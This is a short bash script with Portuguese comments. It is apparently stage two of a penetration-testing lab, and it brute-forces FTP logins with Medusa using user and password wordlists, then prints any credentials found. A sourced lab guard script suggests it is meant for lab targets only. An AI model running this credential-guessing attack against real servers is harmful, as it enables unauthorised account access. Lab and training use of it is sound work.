#!/usr/bin/env bash
# Etapa 2 - Força bruta no FTP com Medusa.
set -e
TARGET="$1"
source "$(dirname "$0")/lab_guard.sh" "$TARGET"
WL="$(dirname "$0")/../wordlists"

mkdir -p evidencias
medusa -h "$TARGET" \
       -U "$WL/users.txt" \
       -P "$WL/passwords.txt" \
       -M ftp -t 6 -f \
       -O evidencias/medusa_ftp.log

echo "[+] Credenciais encontradas:"
grep "ACCOUNT FOUND" evidencias/medusa_ftp.log || echo "    nenhuma"
